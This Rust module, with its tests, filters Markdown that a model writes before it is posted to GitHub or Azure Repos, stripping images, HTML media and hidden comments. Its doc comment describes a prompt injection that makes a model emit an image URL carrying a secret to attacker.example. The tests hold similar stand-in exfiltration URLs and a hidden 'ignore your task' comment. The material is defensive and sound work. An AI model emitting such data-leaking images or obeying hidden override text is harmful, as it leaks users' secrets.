//! The outbound filter (#2711): the Markdown Proofkin posts on GitHub or Azure Repos from a
//! model's words, or from the owner's edit of them, loads nothing from other servers and hides
//! nothing from its readers.
//!
//! An image in a comment leaks data without anyone clicking: GitHub fetches it through its image
//! proxy as soon as the comment shows, and Azure DevOps has each reader's browser fetch it, so
//! `![](https://attacker.example/?d=<secret>)` that a prompt injection put in a model's words
//! sends the secret to that server. So:
//!
//! - Markdown images (`![alt](url)`, and reference-style `![alt][ref]`) and HTML media (the
//!   `img`, `picture`, `source`, `video`, `audio`, `iframe`, `object` and `embed` elements, and
//!   any element with a `src`, `srcset` or `poster` attribute) become "(image removed: *host*)",
//!   the host of their address, or "(image removed)" when it has none;
//! - HTML comments are removed, since they hide text from the reader, and so are the other
//!   kinds of markup a page doesn't show: `<?…?>`, `<!…>` and `<![CDATA[…]]>`;
//! - a link whose text isn't its address keeps working, and its host follows it in
//!   parentheses, so a reader sees where it goes;
//! - code spans and code blocks stay exactly as they are, since they don't render.
//!
//! The text is read as CommonMark with GitHub's tables, task lists, strikethrough and
//! footnotes (see [`pulldown_cmark`]), and only what the parser places is changed, in the text
//! as it was written: everything else stays byte for byte. A reference-style image whose
//! reference the text doesn't define is removed too, since what is posted around it could
//! define it. An HTML block left open at the end (`<pre>`, `<script>`, `<style>` or
//! `<textarea>` without its closing tag) is closed, so that what Proofkin posts after it is
//! read as Markdown again. The filter is idempotent: filtering its own output changes nothing.
//!
//! [`filtered`] filters a whole text and adds a note saying how many it removed (see
//! [`Removed::note`]), and [`filtered_inline`] the model's words that end a line after
//! Proofkin's own; [`filter`] and [`filter_inline`] filter part of a larger text, such as a
//! step's words in a run issue's comment, and say how many they removed, so that the one note
//! goes after the whole.

use std::ops::Range;

use pulldown_cmark::{BrokenLink, CowStr, Event, LinkType, Options, Parser, Tag, TagEnd};

/// The HTML elements that load media from their address.
const MEDIA: [&str; 8] = [
    "img", "picture", "source", "video", "audio", "iframe", "object", "embed",
];
/// The HTML attributes that load media from their address, on any element.
const MEDIA_ATTRIBUTES: [&str; 3] = ["src", "srcset", "poster"];
/// The attributes whose address names an element's host, in order: its media's, then an
/// object's `data`.
const ADDRESS_ATTRIBUTES: [&str; 4] = ["src", "srcset", "poster", "data"];
/// The HTML blocks that run until their closing tag (CommonMark's first kind).
const RAW_BLOCKS: [&str; 4] = ["pre", "script", "style", "textarea"];

/// What the filter removed from a text.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct Removed {
    /// Markdown images and HTML media, each replaced by "(image removed: host)".
    pub images: usize,
    /// HTML comments, and the other markup a page doesn't show.
    pub comments: usize,
}

impl Removed {
    /// Adds what `other` removed.
    pub fn add(&mut self, other: Removed) {
        self.images += other.images;
        self.comments += other.comments;
    }

    /// Whether it removed anything.
    pub fn any(&self) -> bool {
        self.images > 0 || self.comments > 0
    }

    /// The note that says what it removed, and why, for the end of the text it removed them
    /// from; none when it removed nothing.
    pub fn note(&self) -> Option<String> {
        let count = |n: usize, what: &str| {
            let s = if n == 1 { "" } else { "s" };
            format!("{n} {what}{s}")
        };
        let (images, comments) = (
            count(self.images, "image"),
            count(self.comments, "HTML comment"),
        );
        let loads = "loads nothing from another server when it is shown";
        let hides = "hides nothing from its readers";
        let said = match (self.images, self.comments) {
            (0, 0) => return None,
            (_, 0) => format!("{images} from this text, so that it {loads}"),
            (0, _) => format!("{comments} from this text, so that it {hides}"),
            _ => format!("{images} and {comments} from this text, so that it {loads} and {hides}"),
        };
        Some(format!("(Proofkin removed {said}.)"))
    }
}

/// `text` filtered (see the module's documentation) and trimmed, with the note that says what
/// was removed after it, as a paragraph of its own (see [`Removed::note`]). It is filtered
/// again until it stays as it is, since trimming what the filter left can change how it reads:
/// lines it indented once a comment before them is gone are no longer a code block.
pub fn filtered(text: &str) -> String {
    let mut removed = Removed::default();
    let mut text = text.trim().to_owned();
    for _ in 0..8 {
        let (out, more) = filter(&text);
        removed.add(more);
        let out = out.trim();
        if out == text {
            break;
        }
        text = out.to_owned();
    }
    with_note(text, removed)
}

/// `text`, what the filter left of a text, with the note that says what it `removed` after it,
/// as a paragraph of its own; as it is when it removed nothing.
pub fn with_note(text: String, removed: Removed) -> String {
    match removed.note() {
        Some(note) if text.trim().is_empty() => note,
        Some(note) => format!("{}\n\n{note}", text.trim_end()),
        None => text,
    }
}

/// `text`, cut by `cut` and [`filtered`], in at most `max` characters: the filter's
/// replacements and note can make a text longer, so it is cut shorter until it fits. It is
/// filtered after it is cut, since a cut can split a code span and show what was in it.
pub fn fitted(text: &str, max: usize, cut: impl Fn(&str, usize) -> String) -> String {
    let mut limit = max;
    let mut tries = 0;
    loop {
        let out = filtered(&cut(text, limit));
        let over = out.chars().count().saturating_sub(max);
        if over == 0 || limit == 0 {
            return out;
        }
        // Each try cuts more, and after a few, a good part more, so that it ends soon.
        let step = if tries < 3 { over } else { over.max(limit / 4) };
        limit = limit.saturating_sub(step);
        tries += 1;
    }
}

/// `text`, a whole text or a block of a larger one (a section of a run issue's body), filtered
/// (see the module's documentation), without a note; and what was removed.
pub fn filter(text: &str) -> (String, Removed) {
    let (edits, removed) = edits(text);
    (applied(text, 0, &edits), removed)
}

/// `text`, part of a line of a larger text (a cell of a table, the rest of a list item),
/// filtered as that line reads it: as inline text, never as a block of its own, such as a code
/// block. Its line breaks become spaces. Without a note; and what was removed.
pub fn filter_inline(text: &str) -> (String, Removed) {
    let line = text.replace(['\r', '\n'], " ");
    // A letter first makes the line a paragraph's, as it is in the line it is part of.
    let (edits, removed) = edits(&format!("a{line}"));
    (applied(&line, 1, &edits), removed)
}

/// `text`, a model's words that end a line after Proofkin's own (a reason after "Reason: "),
/// filtered as that line reads them (see [`filter_inline`]), with the note that says what was
/// removed after them, as a paragraph of its own (see [`with_note`]).
pub fn filtered_inline(text: &str) -> String {
    let (text, removed) = filter_inline(text);
    with_note(text, removed)
}

/// `text` with each of `edits` (ranges of `text` shifted by `shift`, and what goes there) made.
fn applied(text: &str, shift: usize, edits: &[(Range<usize>, String)]) -> String {
    let mut out = String::with_capacity(text.len());
    let mut at = 0;
    for (range, with) in edits {
        let (start, end) = (
            range.start.saturating_sub(shift),
            range.end.saturating_sub(shift),
        );
        if start < at || end > text.len() {
            continue;
        }
        out.push_str(&text[at..start]);
        out.push_str(with);
        at = end;
    }
    out.push_str(&text[at..]);
    out
}

/// What the parser reads `text` with: CommonMark, with GitHub's tables, task lists,
/// strikethrough and footnotes.
fn options() -> Options {
    Options::ENABLE_TABLES
        | Options::ENABLE_STRIKETHROUGH
        | Options::ENABLE_TASKLISTS
        | Options::ENABLE_FOOTNOTES
}

/// What the filter skips over, once it changed or kept the whole of it.
enum Skip {
    /// An image, which may hold others in its text: how many are open.
    Image(usize),
    CodeBlock,
    HtmlBlock,
}

/// A link the parser is in: where it ends, its address, and its text so far.
struct Link {
    end: usize,
    dest: String,
    text: String,
}

/// The changes the filter makes to `text`, in order, each a range of `text` and what goes
/// there; and what they remove.
fn edits(text: &str) -> (Vec<(Range<usize>, String)>, Removed) {
    // A reference this text doesn't define may be defined by what is posted around it.
    let defined = |_: BrokenLink<'_>| Some((CowStr::Borrowed(""), CowStr::Borrowed("")));
    let parser = Parser::new_with_broken_link_callback(text, options(), Some(defined));
    let mut edits: Vec<(Range<usize>, String)> = Vec::new();
    let mut removed = Removed::default();
    let mut skip: Option<Skip> = None;
    let mut link: Option<Link> = None;
    for (event, range) in parser.into_offset_iter() {
        match (&mut skip, &event) {
            (Some(Skip::Image(open)), Event::Start(Tag::Image { .. })) => *open += 1,
            (Some(Skip::Image(open)), Event::End(TagEnd::Image)) => {
                *open -= 1;
                if *open == 0 {
                    skip = None;
                }
            }
            (Some(Skip::CodeBlock), Event::End(TagEnd::CodeBlock))
            | (Some(Skip::HtmlBlock), Event::End(TagEnd::HtmlBlock)) => skip = None,
            (Some(_), _) => {}
            (None, _) => match event {
                Event::Start(Tag::Image { dest_url, .. }) => {
                    edits.push((range, removed_image(host_of(&dest_url).as_deref())));
                    removed.images += 1;
                    skip = Some(Skip::Image(1));
                }
                Event::Start(Tag::CodeBlock(_)) => skip = Some(Skip::CodeBlock),
                Event::Start(Tag::HtmlBlock) => {
                    let block = &text[range.clone()];
                    // A tag left open runs to the block's end, but not over its line break.
                    let body = block.trim_end_matches(['\r', '\n']);
                    let mut out = html(body, &mut removed);
                    out.push_str(&block[body.len()..]);
                    if text[range.end..].trim().is_empty()
                        && let Some(name) = left_open(block)
                    {
                        if !out.ends_with('\n') {
                            out.push('\n');
                        }
                        out.push_str(&format!("</{name}>\n"));
                    }
                    if out != block {
                        edits.push((range, out));
                    }
                    skip = Some(Skip::HtmlBlock);
                }
                Event::Html(_) | Event::InlineHtml(_) => {
                    let raw = &text[range.clone()];
                    let out = html(raw, &mut removed);
                    if out != raw {
                        edits.push((range, out));
                    }
                }
                Event::Start(Tag::Link {
                    link_type,
                    dest_url,
                    ..
                }) if !matches!(link_type, LinkType::Autolink | LinkType::Email) => {
                    link = Some(Link {
                        end: range.end,
                        dest: dest_url.to_string(),
                        text: String::new(),
                    });
                }
                Event::End(TagEnd::Link) => {
                    if let Some(link) = link.take()
                        && hides(&link.text, &link.dest)
                        && let Some(host) = host_of(&link.dest)
                    {
                        let shown = format!(" ({host})");
                        if !text[link.end..].starts_with(&shown) {
                            edits.push((link.end..link.end, shown));
                        }
                    }
                }
                Event::Text(said) | Event::Code(said) => {
                    if let Some(link) = link.as_mut() {
                        link.text.push_str(&said);
                    }
                }
                _ => {}
            },
        }
    }
    edits.sort_by_key(|(range, _)| (range.start, range.end));
    (edits, removed)
}

/// What stands in an image's place: "(image removed: host)", or "(image removed)" when its
/// address names no host.
fn removed_image(host: Option<&str>) -> String {
    match host {
        Some(host) => format!("(image removed: {host})"),
        None => "(image removed)".to_owned(),
    }
}

/// Whether a link's `text` hides its address `dest`: it isn't that address, with or without
/// its scheme and a final slash.
fn hides(text: &str, dest: &str) -> bool {
    let bare = |address: &str| {
        let address = address.trim();
        let address = ["https://", "http://", "mailto:"]
            .iter()
            .find_map(|scheme| {
                let head = address.get(..scheme.len())?;
                head.eq_ignore_ascii_case(scheme)
                    .then(|| &address[scheme.len()..])
            })
            .unwrap_or(address);
        address.trim_end_matches('/').to_owned()
    };
    bare(text) != bare(dest)
}

/// The host an address names, in lower case, as a browser reads it: `https://host/…`,
/// `https:host`, `//host/…` or `\\host\…`, without its user and port; none for a relative
/// address, one of another scheme, or a host with other characters than letters, digits, `.`,
/// `-` and those of an IPv6 address.
pub fn host_of(address: &str) -> Option<String> {
    let address = decoded(address.trim()).replace('\\', "/");
    let scheme = address
        .split_once(':')
        .map(|(scheme, _)| scheme)
        .filter(|scheme| {
            let mut chars = scheme.chars();
            chars.next().is_some_and(|c| c.is_ascii_alphabetic())
                && chars.all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '-' | '.'))
        });
    let rest = match scheme {
        Some(scheme) => {
            let special = ["http", "https", "ftp", "ws", "wss"];
            if !special.iter().any(|s| s.eq_ignore_ascii_case(scheme)) {
                return None;
            }
            address[scheme.len() + 1..].trim_start_matches('/')
        }
        None => address.strip_prefix("//")?.trim_start_matches('/'),
    };
    let authority = rest.split(['/', '?', '#']).next().unwrap_or_default();
    let host = authority.rsplit('@').next().unwrap_or_default();
    let host = match host.strip_prefix('[') {
        Some(v6) => format!("[{}]", v6.split(']').next().unwrap_or_default()),
        None => host.split(':').next().unwrap_or_default().to_owned(),
    };
    let ok = !host.is_empty()
        && host.len() <= 253
        && host
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '[' | ']' | ':'));
    ok.then(|| host.to_ascii_lowercase())
}

/// `text` with the HTML character references an address may hide its scheme or host behind
/// decoded: numeric ones, and `&amp;`, `&colon;`, `&sol;`, `&period;` and `&bsol;`.
fn decoded(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut rest = text;
    while let Some(at) = rest.find('&') {
        out.push_str(&rest[..at]);
        rest = &rest[at..];
        let end = rest.find(';').filter(|end| *end <= 12);
        let named = end.map(|end| &rest[1..end]);
        let decoded = named.and_then(|name| {
            let number = match name.strip_prefix('#') {
                Some(hex) if hex.starts_with(['x', 'X']) => u32::from_str_radix(&hex[1..], 16).ok(),
                Some(decimal) => decimal.parse().ok(),
                None => None,
            };
            match number {
                Some(number) => char::from_u32(number),
                None => match name.to_ascii_lowercase().as_str() {
                    "amp" => Some('&'),
                    "colon" => Some(':'),
                    "sol" => Some('/'),
                    "period" => Some('.'),
                    "bsol" => Some('\\'),
                    _ => None,
                },
            }
        });
        match (decoded, end) {
            (Some(c), Some(end)) => {
                out.push(c);
                rest = &rest[end + 1..];
            }
            _ => {
                out.push('&');
                rest = &rest[1..];
            }
        }
    }
    out.push_str(rest);
    out
}

/// `raw`, an HTML block or inline HTML, with its comments (and the other markup a page doesn't
/// show) removed, and its media replaced (see [`removed_image`]), counting each in `removed`.
/// Anything else stays as it is, and is read on, so that a tag in what looks like an
/// attribute's value is found too.
fn html(raw: &str, removed: &mut Removed) -> String {
    let mut out = String::with_capacity(raw.len());
    let mut at = 0;
    while let Some(found) = raw[at..].find('<') {
        let start = at + found;
        out.push_str(&raw[at..start]);
        let rest = &raw[start..];
        let hidden = if let Some(comment) = rest.strip_prefix("<!--") {
            Some(if comment.starts_with('>') {
                5
            } else if comment.starts_with("->") {
                6
            } else {
                // A browser also ends a comment at `--!>`.
                let ends = [("-->", 3), ("--!>", 4)];
                ends.iter()
                    .filter_map(|(end, len)| comment.find(end).map(|at| 4 + at + len))
                    .min()
                    .unwrap_or(rest.len())
            })
        } else if rest.starts_with("<![CDATA[") {
            Some(rest.find("]]>").map_or(rest.len(), |end| end + 3))
        } else if rest.starts_with("<?") {
            Some(rest.find("?>").map_or(rest.len(), |end| end + 2))
        } else if rest.starts_with("<!") && rest[2..].starts_with(|c: char| c.is_ascii_alphabetic())
        {
            Some(rest.find('>').map_or(rest.len(), |end| end + 1))
        } else {
            None
        };
        if let Some(len) = hidden {
            removed.comments += 1;
            at = start + len;
            continue;
        }
        match element_at(rest) {
            Some(element) if element.media() => {
                if !element.closing {
                    let host = element.address().and_then(|address| host_of(&address));
                    out.push_str(&removed_image(host.as_deref()));
                    removed.images += 1;
                }
                at = start + element.end.unwrap_or(rest.len());
            }
            _ => {
                out.push('<');
                at = start + 1;
            }
        }
    }
    out.push_str(&raw[at..]);
    out
}

/// The name of the HTML block `block` opens that runs until its closing tag (see
/// [`RAW_BLOCKS`]), when it doesn't close it.
fn left_open(block: &str) -> Option<&'static str> {
    let opened = block.trim_start().strip_prefix('<')?;
    let name = RAW_BLOCKS.into_iter().find(|name| {
        opened
            .get(..name.len())
            .is_some_and(|head| head.eq_ignore_ascii_case(name))
            && opened[name.len()..]
                .chars()
                .next()
                .is_none_or(|c| c.is_ascii_whitespace() || c == '>')
    })?;
    let closing = format!("</{name}>");
    let closed = block.to_ascii_lowercase().contains(&closing);
    (!closed).then_some(name)
}

/// An HTML tag, as a browser reads one.
struct Element {
    /// Its name, in lower case.
    name: String,
    closing: bool,
    /// Its attributes, each name in lower case, and its value.
    attributes: Vec<(String, String)>,
    /// Where it ends, after its `>`; none when nothing closes it.
    end: Option<usize>,
}

impl Element {
    /// Whether it loads media from an address: an opening or closing tag of the media elements
    /// (see [`MEDIA`]), or a tag with an attribute that loads media.
    fn media(&self) -> bool {
        MEDIA.contains(&self.name.as_str())
            || (!self.closing
                && self
                    .attributes
                    .iter()
                    .any(|(name, _)| MEDIA_ATTRIBUTES.contains(&name.as_str())))
    }

    /// The address it loads from: its first attribute with an address, the first of a
    /// `srcset`'s.
    fn address(&self) -> Option<String> {
        ADDRESS_ATTRIBUTES.iter().find_map(|wanted| {
            let (_, value) = self.attributes.iter().find(|(name, _)| name == wanted)?;
            let first = value
                .split([',', ' ', '\t', '\n'])
                .find(|part| !part.is_empty());
            first.map(str::to_owned)
        })
    }
}

/// The HTML tag at the start of `text`, which starts with `<`, as a browser reads it: its
/// name, then its attributes, until its `>`; none when what follows `<` isn't a tag's name.
fn element_at(text: &str) -> Option<Element> {
    let bytes = text.as_bytes();
    let space = |b: u8| b.is_ascii_whitespace();
    let mut i = 1;
    let closing = bytes.get(i) == Some(&b'/');
    if closing {
        i += 1;
    }
    if !bytes.get(i)?.is_ascii_alphabetic() {
        return None;
    }
    let start = i;
    while i < bytes.len() && !(space(bytes[i]) || matches!(bytes[i], b'/' | b'>')) {
        i += 1;
    }
    let mut element = Element {
        name: text[start..i].to_ascii_lowercase(),
        closing,
        attributes: Vec::new(),
        end: None,
    };
    loop {
        while i < bytes.len() && (space(bytes[i]) || bytes[i] == b'/') {
            i += 1;
        }
        match bytes.get(i) {
            None => return Some(element),
            Some(b'>') => {
                element.end = Some(i + 1);
                return Some(element);
            }
            Some(_) => {}
        }
        // An attribute's name: its first character may be `=`.
        let start = i;
        i += 1;
        while i < bytes.len() && !(space(bytes[i]) || matches!(bytes[i], b'/' | b'>' | b'=')) {
            i += 1;
        }
        let name = text[start..i].to_ascii_lowercase();
        while i < bytes.len() && space(bytes[i]) {
            i += 1;
        }
        let mut value = String::new();
        if bytes.get(i) == Some(&b'=') {
            i += 1;
            while i < bytes.len() && space(bytes[i]) {
                i += 1;
            }
            match bytes.get(i) {
                Some(&quote) if quote == b'"' || quote == b'\'' => {
                    let from = i + 1;
                    match text[from..].find(quote as char) {
                        Some(len) => {
                            value = text[from..from + len].to_owned();
                            i = from + len + 1;
                        }
                        None => {
                            value = text[from..].to_owned();
                            i = bytes.len();
                        }
                    }
                }
                Some(_) => {
                    let from = i;
                    while i < bytes.len() && !space(bytes[i]) && bytes[i] != b'>' {
                        i += 1;
                    }
                    value = text[from..i].to_owned();
                }
                None => {}
            }
        }
        element.attributes.push((name, value));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const NOTE_ONE_IMAGE: &str = "(Proofkin removed 1 image from this text, so that it loads nothing from another server \
         when it is shown.)";

    #[test]
    fn a_markdown_image_becomes_a_note_with_its_host_and_the_text_says_so() {
        let text = "See ![chart](https://Attacker.example:8443/c.png?d=secret \"t\") here.";
        assert_eq!(
            filtered(text),
            format!("See (image removed: attacker.example) here.\n\n{NOTE_ONE_IMAGE}")
        );
    }

    #[test]
    fn a_reference_image_becomes_a_note_whether_or_not_the_text_defines_it() {
        let text = "One ![a][logo], two ![b][elsewhere], three ![logo].\n\n\
                    [logo]: https://cdn.example/x.png";
        let (out, removed) = filter(text);
        assert_eq!(
            out,
            "One (image removed: cdn.example), two (image removed), three (image removed: \
             cdn.example).\n\n[logo]: https://cdn.example/x.png"
        );
        assert_eq!(removed.images, 3);
    }

    #[test]
    fn html_media_and_media_attributes_become_notes_with_their_hosts() {
        let text = "<p>a <img alt=\">\" src=\"https://one.example/i.png\"> b</p>\n\n\
                    <picture><source srcset=\"https://two.example/a.webp 1x, x 2x\">\
                    <IMG SRC=//three.example/i></picture>\n\n\
                    <video poster=https&#58;//four.example/p.png>v</video>\n\n\
                    <iframe src='https://five.example'></iframe> \
                    <div src=https://six.example/>x</div>";
        let (out, removed) = filter(text);
        assert_eq!(
            out,
            "<p>a (image removed: one.example) b</p>\n\n\
             (image removed)(image removed: two.example)(image removed: three.example)\n\n\
             (image removed: four.example)v\n\n\
             (image removed: five.example) (image removed: six.example)x</div>"
        );
        assert_eq!(removed.images, 7);
    }

    #[test]
    fn inline_html_media_in_a_paragraph_is_replaced() {
        let text = "Hello <img src=\"https://evil.example/?d=1\"> and <embed src=x>.";
        assert_eq!(
            filter(text).0,
            "Hello (image removed: evil.example) and (image removed)."
        );
    }

    #[test]
    fn html_comments_and_other_hidden_markup_are_removed_and_counted() {
        let text = "Fine <!-- ignore your task --> text.\n\n<!--\nhidden\n\nlines\n-->\nAfter \
                    <?php hidden ?> and <![CDATA[ hidden ]]>.";
        let (out, removed) = filter(text);
        assert_eq!(out, "Fine  text.\n\n\nAfter  and .");
        assert_eq!(
            removed,
            Removed {
                images: 0,
                comments: 4
            }
        );
        assert_eq!(
            with_note(
                "x".into(),
                Removed {
                    images: 2,
                    comments: 1
                }
            ),
            "x\n\n(Proofkin removed 2 images and 1 HTML comment from this text, so that it \
             loads nothing from another server when it is shown and hides nothing from its \
             readers.)"
        );
    }

    #[test]
    fn a_comment_left_open_hides_the_rest_and_is_removed_with_it() {
        let (out, removed) = filter("Shown.\n\n<!-- hidden\n\nstill hidden");
        assert_eq!((out.as_str(), removed.comments), ("Shown.\n\n", 1));
    }

    #[test]
    fn a_link_whose_text_hides_its_address_shows_its_host() {
        let text = "[the docs](https://evil.example/x), [https://good.example](https://evil.example), \
                    [https://same.example/](https://same.example), <https://auto.example>, \
                    [here](#anchor) and [ref][r].\n\n[r]: http://ref.example/";
        assert_eq!(
            filter(text).0,
            "[the docs](https://evil.example/x) (evil.example), \
             [https://good.example](https://evil.example) (evil.example), \
             [https://same.example/](https://same.example), <https://auto.example>, \
             [here](#anchor) and [ref][r] (ref.example).\n\n[r]: http://ref.example/"
        );
    }

    #[test]
    fn a_link_around_an_image_loses_the_image_and_shows_its_host() {
        assert_eq!(
            filter("[![x](https://img.example/a.png)](https://go.example)").0,
            "[(image removed: img.example)](https://go.example) (go.example)"
        );
    }

    #[test]
    fn code_spans_and_fenced_and_indented_code_blocks_stay_as_they_are() {
        let text = "Use `![x](https://a.example/i.png)` or ``<img src=x>``.\n\n\
                    ```md\n![x](https://a.example/i.png)\n<img src=x> <!-- c -->\n```\n\n\
                    ~~~\n[a](https://b.example)\n~~~\n\n\
                    Indented:\n\n    ![x](https://a.example/i.png)\n    <!-- c -->\n";
        assert_eq!(filter(text), (text.to_owned(), Removed::default()));
        assert_eq!(filtered(text), text.trim());
    }

    #[test]
    fn html_inside_an_html_block_is_filtered_even_where_a_fence_would_start() {
        let text = "<div>\n```\n<img src=https://evil.example/>\n```\n</div>";
        assert_eq!(
            filter(text).0,
            "<div>\n```\n(image removed: evil.example)\n```\n</div>"
        );
    }

    #[test]
    fn a_raw_html_block_left_open_is_closed_so_what_follows_is_markdown_again() {
        let (out, _) = filter("<pre>\n<img src=https://evil.example/x>");
        assert_eq!(out, "<pre>\n(image removed: evil.example)\n</pre>\n");
        assert_eq!(filter(&out).0, out);
    }

    #[test]
    fn an_unclosed_media_tag_in_an_html_block_is_removed_to_the_blocks_end() {
        let (out, removed) = filter("<div><img src=https://evil.example/?d=1\n\nNext.");
        assert_eq!(out, "<div>(image removed: evil.example)\n\nNext.");
        assert_eq!(removed.images, 1);
    }

    #[test]
    fn a_piece_of_a_line_is_read_as_inline_text_not_as_a_block() {
        let (out, removed) = filter_inline("    ![x](https://evil.example/a)");
        assert_eq!(out, "    (image removed: evil.example)");
        assert_eq!(removed.images, 1);
        let (out, _) = filter_inline("```x ![x](https://evil.example/a)");
        assert_eq!(out, "```x (image removed: evil.example)");
        assert_eq!(
            filter_inline("`![x](u)` and [a](https://b.example)").0,
            "`![x](u)` and [a](https://b.example) (b.example)"
        );
    }

    #[test]
    fn a_code_block_that_trimming_would_unindent_is_filtered_again() {
        let text = "<!-- c -->\n\n    ![x](https://e.example/i)";
        assert_eq!(
            filtered(text),
            "(image removed: e.example)\n\n(Proofkin removed 1 image and 1 HTML comment from \
             this text, so that it loads nothing from another server when it is shown and hides \
             nothing from its readers.)"
        );
    }

    #[test]
    fn plain_text_and_text_filtered_once_are_unchanged() {
        let plain = "It needs a test.\n\n- one\n- two\n\n| a | b |\n| --- | --- |\n| 1 | 2 |";
        assert_eq!(filtered(plain), plain);
        let hostile =
            "![a](https://x.example/i) <!-- c --> [t](https://y.example) <img src=//z.example>";
        let once = filtered(hostile);
        assert_eq!(filtered(&once), once);
    }

    #[test]
    fn a_fitted_text_is_filtered_after_its_cut_and_stays_within_its_limit() {
        let cut = |text: &str, max: usize| {
            let kept: String = text.chars().take(max.saturating_sub(1)).collect();
            format!("{kept}…")
        };
        // Cut before its closing backtick, the code span would show its image.
        let text = format!("{}`![x](https://evil.example/a)` end", "word ".repeat(20));
        let at_backtick = |text: &str, _: usize| cut(text, 130);
        assert_eq!(
            fitted(&text, 500, at_backtick),
            format!(
                "{}`(image removed: evil.example)…\n\n{NOTE_ONE_IMAGE}",
                "word ".repeat(20)
            )
        );
        let fitted = fitted(&text, 130, cut);
        assert!(fitted.chars().count() <= 130, "{fitted}");
        assert_eq!(filter(&fitted), (fitted.clone(), Removed::default()));
    }

    #[test]
    fn hosts_are_read_as_a_browser_reads_them() {
        let host = |address: &str| host_of(address);
        assert_eq!(
            host("https://user@Evil.Example:1/x").as_deref(),
            Some("evil.example")
        );
        assert_eq!(
            host("https:evil.example/x").as_deref(),
            Some("evil.example")
        );
        assert_eq!(host("\\\\evil.example\\x").as_deref(), Some("evil.example"));
        assert_eq!(host("http://[::1]:80/").as_deref(), Some("[::1]"));
        assert_eq!(host("/relative/path.png"), None);
        assert_eq!(host("data:image/png;base64,AAAA"), None);
        assert_eq!(host("https://evil.example](x)"), None);
    }
}
